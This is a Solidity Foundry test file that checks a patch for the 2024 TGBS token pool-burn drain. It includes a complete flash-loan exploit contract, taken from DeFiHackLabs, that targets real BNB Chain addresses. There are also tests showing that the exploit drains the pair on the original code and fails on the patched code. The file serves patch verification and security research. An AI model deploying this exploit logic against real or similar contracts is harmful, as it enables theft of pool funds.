// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the TGBS (Mar 2024) pool-burn drain.
//
// The fix (patch/fix.diff): TGBS._burnPool() re-arms its latch with
// `_burnBlock = block.number + 28800 / 24` instead of `_burnBlock += 28800 / 24`. A stale
// latch can then pay out one 0.3% pool burn, not one burn per 1,200 blocks of backlog. The
// patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/tgbs.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-TGBS_exp --match-path test/TGBS_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ITGBSLike is IERC20Like {
    function _burnBlock() external view returns (uint256);
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPairLike {
    function getReserves() external view returns (uint112, uint112, uint32);
}

IDPP constant DPP_ORACLE = IDPP(0x05d968B7101701b6AD5a69D45323746E9a791eB5);
IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
ITGBSLike constant TGBS = ITGBSLike(0xedecfA18CAE067b2489A2287784a543069f950F4);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPairLike constant PAIR = IPairLike(0x779a0E4799488d2fCAc65f5fb8Eb65dBbF08cE43); // token0 = WBNB, token1 = TGBS

function _swap(address tokenIn, address tokenOut, uint256 amountIn, address to) {
    address[] memory path = new address[](2);
    path[0] = tokenIn;
    path[1] = tokenOut;
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, to, block.timestamp + 10);
}

/// The DeFiHackLabs attack from test/TGBS_exp.sol (testExploit + DPPFlashLoanCall), moved into
/// its own contract so it can run against both versions. Same calls, same constants.
contract TGBSAttacker {
    function run() external {
        uint256 baseAmount = WBNB.balanceOf(address(DPP_ORACLE));
        DPP_ORACLE.flashLoan(baseAmount, 0, address(this), abi.encodePacked(uint32(0)));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        WBNB.approve(address(ROUTER), baseAmount);
        _swap(address(WBNB), address(TGBS), baseAmount, address(this));

        uint256 i;
        while (i < 1600) {
            TGBS.transfer(address(this), 1);
            uint256 burnBlock = TGBS._burnBlock();
            if (burnBlock != block.number) {
                ++i;
            }
        }
        TGBS.approve(address(ROUTER), TGBS.balanceOf(address(this)));
        _swap(address(TGBS), address(WBNB), TGBS.balanceOf(address(this)), address(this));

        WBNB.transfer(address(DPP_ORACLE), baseAmount);
    }
}

contract TGBSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xedecfa18cae067b2489a2287784a543069f950f4.hex";
    uint256 constant BURN_STEP = 28800 / 24; // 1,200 blocks

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 36_725_819);
        vm.label(address(DPP_ORACLE), "DPPOracle");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(TGBS), "TGBS");
        vm.label(address(ROUTER), "Router");
        vm.label(address(PAIR), "TGBS/WBNB Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(TGBS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (TGBSAttacker) {
        return new TGBSAttacker{salt: bytes32(uint256(0x7765))}();
    }

    /// Control: on the original code the attack fires 1,600 pool burns and drains the pair's WBNB.
    function test_vulnerable_drainsPairWbnb() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        emit log_named_uint("vulnerable: _burnBlock at the fork block", TGBS._burnBlock());
        emit log_named_uint("vulnerable: block.number", block.number);
        TGBSAttacker attacker = _deployAttacker();
        attacker.run();
        (, uint112 tgbsReserve,) = PAIR.getReserves();
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("vulnerable: pair TGBS reserve after", tgbsReserve, 18);
        assertGt(WBNB.balanceOf(address(attacker)), 366 ether, "attacker should net > 366 WBNB");
        assertLt(WBNB.balanceOf(address(PAIR)), 10 ether, "pair WBNB should be drained");
    }

    /// The same attack on the patched code, from the same fork state: one burn fires, the sell
    /// cannot cover the flash loan, the repayment reverts and the pair keeps all of its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        uint256 pairTgbsBefore = TGBS.balanceOf(address(PAIR));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();
        uint256 burnBlockBefore = TGBS._burnBlock();

        TGBSAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes("")); // WBNB.transfer(DPPOracle, baseAmount): balance too low
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(TGBS.balanceOf(address(PAIR)), pairTgbsBefore, "pair keeps its TGBS");
        assertEq(r0After, r0Before, "WBNB reserve unchanged");
        assertEq(r1After, r1Before, "TGBS reserve unchanged");
        assertEq(TGBS._burnBlock(), burnBlockBefore, "latch rolled back with the revert");
    }

    /// The burst itself, without the flash loan: on the patched code 1,600 self-transfers from a
    /// holder burn the pool exactly once (0.3%) instead of 1,600 times.
    function test_patched_burstBurnsOnlyOnce() public {
        _applyPatch();
        address holder = makeAddr("holder");
        _buyTgbs(holder, 1 ether);
        uint256 pairTgbsBefore = TGBS.balanceOf(address(PAIR));

        vm.startPrank(holder);
        for (uint256 i; i < 1600; ++i) {
            TGBS.transfer(holder, 1);
        }
        vm.stopPrank();

        uint256 pairTgbsAfter = TGBS.balanceOf(address(PAIR));
        emit log_named_decimal_uint("patched: pair TGBS before the burst", pairTgbsBefore, 18);
        emit log_named_decimal_uint("patched: pair TGBS after 1,600 self-transfers", pairTgbsAfter, 18);
        assertEq(pairTgbsAfter, pairTgbsBefore - (pairTgbsBefore * 3) / 1000, "exactly one 0.3% burn");
        assertEq(TGBS._burnBlock(), block.number + BURN_STEP, "latch re-armed an hour ahead");
    }

    /// The token still works as designed on the patched code: a buy, then plain transfers that
    /// trigger the 0.3% pool burn once, nothing for the next 1,200 blocks, and again after that.
    function test_patched_hourlyPoolBurnStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 bought = _buyTgbs(alice, 1 ether);
        assertGt(bought, 0, "buy works");

        // First plain transfer: tokens move and the stale latch pays out one burn.
        uint256 pairBefore = TGBS.balanceOf(address(PAIR));
        vm.prank(alice);
        TGBS.transfer(bob, 1000 ether);
        assertEq(TGBS.balanceOf(bob), 1000 ether, "plain transfer moves the full amount");
        assertEq(TGBS.balanceOf(address(PAIR)), pairBefore - (pairBefore * 3) / 1000, "one 0.3% burn");
        (, uint112 tgbsReserve,) = PAIR.getReserves();
        assertEq(tgbsReserve, TGBS.balanceOf(address(PAIR)), "pair synced");
        assertEq(TGBS._burnBlock(), block.number + BURN_STEP, "next burn an hour from now");

        // Within the hour: no burn.
        vm.roll(block.number + BURN_STEP);
        pairBefore = TGBS.balanceOf(address(PAIR));
        vm.prank(bob);
        TGBS.transfer(alice, 1 ether);
        assertEq(TGBS.balanceOf(address(PAIR)), pairBefore, "no burn before the hour is up");

        // After the hour: the next transfer burns again and re-arms.
        vm.roll(block.number + 1);
        pairBefore = TGBS.balanceOf(address(PAIR));
        vm.prank(bob);
        TGBS.transfer(alice, 1 ether);
        assertEq(TGBS.balanceOf(address(PAIR)), pairBefore - (pairBefore * 3) / 1000, "hourly burn fires again");
        assertEq(TGBS._burnBlock(), block.number + BURN_STEP, "re-armed from the current block");
    }

    function _buyTgbs(address buyer, uint256 wbnbIn) internal returns (uint256 bought) {
        deal(address(WBNB), buyer, wbnbIn);
        uint256 before = TGBS.balanceOf(buyer);
        vm.startPrank(buyer);
        WBNB.approve(address(ROUTER), wbnbIn);
        _swap(address(WBNB), address(TGBS), wbnbIn, buyer);
        vm.stopPrank();
        bought = TGBS.balanceOf(buyer) - before;
    }
}
